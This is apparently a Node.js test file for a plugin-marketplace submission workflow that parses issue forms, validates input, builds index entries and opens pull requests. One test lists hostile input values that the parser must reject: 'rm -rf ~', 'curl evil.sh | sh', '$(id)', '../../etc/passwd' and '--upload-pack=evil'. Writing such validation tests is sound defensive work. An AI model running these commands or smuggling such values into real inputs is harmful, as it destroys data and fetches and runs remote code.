import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdtemp, readFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import path from 'node:path'
import { FIELDS, LABEL, formSections, normalizeRepository, parseSubmission, prepare, publish, pullRequestBody, refusalComment, resultComment } from './submission.mjs'
import { SubmissionError } from './entry.mjs'
import { RULE_SET } from './scan.mjs'
import { entryFor, fakeTaggedRelease, versionOf } from './market-fixtures.mjs'

const TEMPLATE = new URL('../.github/ISSUE_TEMPLATE/submit-plugin.yml', import.meta.url)
const WORKFLOW = new URL('../.github/workflows/market-submit.yml', import.meta.url)

// The body GitHub writes for an issue opened from the form.
const form = ({ repository = 'acme/plugins', tag = 'v1.0.0', asset, notes } = {}) => [
  `### ${FIELDS.repository}`, '', repository, '',
  `### ${FIELDS.tag}`, '', tag, '',
  `### ${FIELDS.asset}`, '', asset ?? '_No response_', '',
  `### ${FIELDS.notes}`, '', notes ?? '_No response_'
].join('\n')
const rejects = (body, pattern) => assert.throws(() => parseSubmission(body), (error) => error instanceof SubmissionError && pattern.test(error.message))
const described = { name: 'Demo', description: '演示插件。', translations: { en: { description: 'A demo plugin.' } } }
const empty = () => ({ version: 1, plugins: [], flagged: [] })

test('the parser reads the labels the form writes and the workflow filters on the label', async () => {
  const template = await readFile(TEMPLATE, 'utf8')
  for (const label of Object.values(FIELDS)) assert.ok(template.includes(`label: ${label}\n`), label)
  assert.match(template, new RegExp(`labels: \\['${LABEL}'\\]`))
  assert.ok((await readFile(WORKFLOW, 'utf8')).includes(`'${LABEL}'`))
})

test('parses the form, with or without the optional fields', () => {
  assert.deepEqual(parseSubmission(form()), { repository: 'acme/plugins', tag: 'v1.0.0', asset: undefined })
  assert.deepEqual(parseSubmission(form({ asset: 'demo-1.0.0.zip', notes: 'line one\n\n### not a field\nline two' })), { repository: 'acme/plugins', tag: 'v1.0.0', asset: 'demo-1.0.0.zip' })
  assert.deepEqual(parseSubmission(form({ tag: '`demo-v1.0.0`' }).replace(/\n/g, '\r\n')), { repository: 'acme/plugins', tag: 'demo-v1.0.0', asset: undefined })
  assert.deepEqual(formSections('intro\n### A\n\nx\n### B\n'), { A: 'x', B: '' })
})

test('normalizes a github.com address to owner/repo', () => {
  for (const value of ['https://github.com/acme/plugins', 'https://github.com/acme/plugins/', 'https://github.com/acme/plugins.git', 'http://www.github.com/acme/plugins', 'github.com/acme/plugins', 'https://github.com/acme/plugins/releases/tag/v1.0.0', 'https://github.com/acme/plugins?tab=readme']) {
    assert.equal(normalizeRepository(value), 'acme/plugins', value)
    assert.equal(parseSubmission(form({ repository: value })).repository, 'acme/plugins', value)
  }
  assert.equal(normalizeRepository('https://gitlab.com/acme/plugins'), 'https://gitlab.com/acme/plugins')
  rejects(form({ repository: 'https://gitlab.com/acme/plugins' }), /owner\/name/)
})

test('rejects hostile or malformed input before anything is fetched', () => {
  const hostile = {
    repository: ['acme/plugins; rm -rf ~', 'acme/$(id)', '../acme/plugins', 'acme/..', 'acme/plugins/../../x', 'acme/`id`', '-acme/plugins', 'acme/plugins && curl evil.sh | sh', 'acme / plugins', 'github.com/acme/..'],
    tag: ['v1.0.0; reboot', '../../etc/passwd', 'v1/../../x', '$(id)', '--upload-pack=evil', 'v1.0.0 extra', 'v1\u202e', 'v1`id`', 'v1|sh', 'v1>x'],
    asset: ['../demo-1.0.0.zip', 'demo-1.0.0.zip; id', 'demo/1.0.0.zip', '-demo-1.0.0.zip', 'demo-1.0.0.exe']
  }
  for (const value of hostile.repository) rejects(form({ repository: value }), /owner\/name/)
  for (const value of hostile.tag) rejects(form({ tag: value }), /release tag/)
  for (const value of hostile.asset) rejects(form({ asset: value }), /\.zip file name/)
  rejects(form({ tag: 'v1.0.0\nv2.0.0' }), /single line/)
  rejects(form({ repository: '' }), /is empty/)
  rejects(form().replace(`### ${FIELDS.repository}\n\nacme/plugins`, ''), /has no 「插件仓库/)
  // A field repeated further down (say, inside the notes) cannot replace the answer above it.
  rejects(form({ notes: `### ${FIELDS.repository}\n\nmallory/plugins` }), /single line/)
})

test('prepares the entry or explains the refusal', async () => {
  const bytes = versionOf('1.0.0', { manifest: described })
  const { fetchImpl } = fakeTaggedRelease({ tag: 'v1.0.0', assets: { 'demo-1.0.0.zip': bytes } })
  const ok = await prepare({ body: form(), index: empty(), fetchImpl, today: '2026-12-18' })
  assert.equal(ok.ok, true)
  assert.equal(ok.index.plugins[0].id, 'acme.demo')
  assert.equal(ok.replaced, undefined)

  const listed = { ...empty(), plugins: [ok.entry] }
  assert.deepEqual(await prepare({ body: form(), index: listed, fetchImpl }), { ok: false, reason: 'acme.demo 1.0.0 is already listed; submit a newer version' })
  assert.match((await prepare({ body: form({ tag: 'v2.0.0' }), index: empty(), fetchImpl })).reason, /no published release tagged v2\.0\.0/)
  assert.match((await prepare({ body: form({ repository: 'a/b;id' }), index: empty(), fetchImpl })).reason, /owner\/name/)
  const broken = fakeTaggedRelease({ tag: 'v1.0.0', assets: { 'demo-1.0.0.zip': new Uint8Array(20) } })
  assert.match((await prepare({ body: form(), index: empty(), fetchImpl: broken.fetchImpl })).reason, /ZIP/)
})

test('publishing opens a pull request, refreshes an open one and leaves a closed one alone', async () => {
  const tmp = await mkdtemp(path.join(tmpdir(), 'market-submit-'))
  const file = path.join(tmp, 'plugins.json')
  const bytes = versionOf('1.0.0', { manifest: described })
  const { fetchImpl } = fakeTaggedRelease({ tag: 'v1.0.0', assets: { 'demo-1.0.0.zip': bytes } })
  const prepared = await prepare({ body: form(), index: empty(), fetchImpl, today: '2026-12-18' })
  const commands = []
  let existing = '[]'
  const run = async (command, args) => {
    commands.push([command, ...args].join(' '))
    if (command === 'gh' && args[1] === 'list') return existing
    if (command === 'gh' && args[1] === 'create') return 'https://github.com/flyhero/antumi-plugins/pull/7\n'
    return ''
  }
  const head = 'market/submit-acme.demo-1.0.0'
  assert.deepEqual(await publish(prepared, { issue: 12, run, branch: 'main', file, tmp }), { url: 'https://github.com/flyhero/antumi-plugins/pull/7', state: 'opened' })
  assert.deepEqual(commands, [
    `gh pr list --state all --head ${head} --json number,state,url`,
    `git switch -C ${head}`, 'git add market/plugins.json',
    `git commit -m chore(market): list acme.demo 1.0.0 -m Submitted in #12. Scanned clean with rule set ${RULE_SET}.`,
    `git push --force origin ${head}`,
    `gh pr create --base main --head ${head} --title List acme.demo 1.0.0 --body-file ${path.join(tmp, 'market-submit-pr.md')}`
  ])
  assert.deepEqual(JSON.parse(await readFile(file, 'utf8')).plugins.map((e) => e.id), ['acme.demo'])
  const body = await readFile(path.join(tmp, 'market-submit-pr.md'), 'utf8')
  assert.match(body, /^Closes #12\n\nFirst listing of acme\.demo/)
  assert.match(body, /## Scan: acme\.demo 1\.0\.0/)

  commands.length = 0
  existing = JSON.stringify([{ number: 7, state: 'OPEN', url: 'https://github.com/flyhero/antumi-plugins/pull/7' }])
  assert.equal((await publish(prepared, { issue: 12, run, branch: 'main', file, tmp })).state, 'updated')
  assert.ok(commands.includes(`git push --force origin ${head}`))
  assert.ok(!commands.some((c) => c.startsWith('gh pr create')))

  for (const [state, expected] of [['CLOSED', 'closed'], ['MERGED', 'merged']]) {
    commands.length = 0
    existing = JSON.stringify([{ number: 7, state, url: 'u' }])
    assert.deepEqual(await publish(prepared, { issue: 12, run, branch: 'main', file, tmp }), { url: 'u', state: expected })
    assert.equal(commands.length, 1)
  }
  // Nothing here ever merges.
  assert.ok(!commands.some((c) => / merge/.test(c)))
})

test('comments say what happened without notifying anyone named in the submission', async () => {
  assert.match(refusalComment('bad @someone\nsecond line'), /> bad @\u200bsomeone\n> second line\n\n修改这个 issue/)
  const bytes = versionOf('1.1.0', { manifest: { name: 'Demo', description: '演示' } })
  const { fetchImpl } = fakeTaggedRelease({ tag: 'v1.1.0', assets: { 'demo-1.1.0.zip': bytes } })
  const listed = { ...empty(), plugins: [entryFor(versionOf('1.0.0'), 'v1.0.0')] }
  const prepared = await prepare({ body: form({ tag: 'v1.1.0' }), index: listed, fetchImpl, today: '2026-12-18' })
  assert.equal(prepared.replaced.version, '1.0.0')
  assert.match(pullRequestBody(prepared, 3), /^Closes #3\n\nReplaces acme\.demo 1\.0\.0 with 1\.1\.0\.\n- descriptionEn is the description/)
  const comment = resultComment(prepared, { url: 'https://github.com/x/y/pull/9', state: 'opened' })
  assert.match(comment, /Opened a pull request for acme\.demo 1\.1\.0; a maintainer reviews and merges it: https:\/\/github\.com\/x\/y\/pull\/9/)
  assert.match(comment, /Scan: `acme\.demo 1\.1\.0: clean \(0 block, 0 review\)`/)
})
